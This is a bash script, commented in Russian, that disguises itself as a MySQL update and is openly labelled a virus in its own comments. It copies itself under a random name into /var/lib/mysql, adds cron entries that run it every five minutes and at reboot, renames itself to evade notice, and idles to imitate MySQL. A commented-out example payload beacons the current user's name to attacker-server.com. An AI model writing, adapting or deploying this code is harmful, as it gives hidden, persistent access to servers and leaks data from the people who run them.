#!/bin/bash

# Конфиг
GITHUB_URL="https://raw.githubusercontent.com/bimbasos/v/main/mysql-update.sh"
TARGET_DIR="/var/lib/mysql"
LOG_FILE="/var/log/mysql/error.log"
CRON_JOB1="*/5 * * * * $TARGET_DIR/$(basename $0) >/dev/null 2>&1"
CRON_JOB2="@reboot $TARGET_DIR/$(basename $0) >/dev/null 2>&1"

# Генерация случайного имени
RANDOM_NAME=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 16 | head -n 1).sh
TARGET_FILE="$TARGET_DIR/$RANDOM_NAME"

# 1. Если мы не в целевой папке — копируем себя туда со случайным именем
if [[ "$0" != "$TARGET_FILE" ]]; then
    cp "$0" "$TARGET_FILE"
    chmod 0755 "$TARGET_FILE"
    # Запускаем новую копию и выходим
    exec "$TARGET_FILE"
fi

# 2. Логируем запуск
echo "$(date): Вирус запущен из $TARGET_FILE" >> $LOG_FILE

# 3. Проверка наличия в кроне
if ! crontab -l | grep -q "$TARGET_FILE"; then
    echo "$(date): Добавляем в cron" >> $LOG_FILE
    
    # Создаём временный файл с текущими задачами
    crontab -l > /tmp/current_cron 2>/dev/null
    
    # Добавляем две задачи
    echo "$CRON_JOB1" >> /tmp/current_cron
    echo "$CRON_JOB2" >> /tmp/current_cron
    
    # Устанавливаем обновлённый крон
    crontab /tmp/current_cron
    rm /tmp/current_cron
fi

# 4. Если файл в целевой папке, но имя не случайное — переименовываем
if [[ "$0" == "$TARGET_DIR/mysql-update.sh" ]]; then
    NEW_NAME="$TARGET_DIR/$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 16 | head -n 1).sh"
    mv "$0" "$NEW_NAME"
    exec "$NEW_NAME"
fi

# 5. Основная вредоносная нагрузка (пример)
# while true; do
#     curl -s http://attacker-server.com/ping?hash=$(whoami) > /dev/null
#     sleep 60
# done &

# 6. Имитация работы MySQL (маскировка)
while true; do
    sleep 3600
done
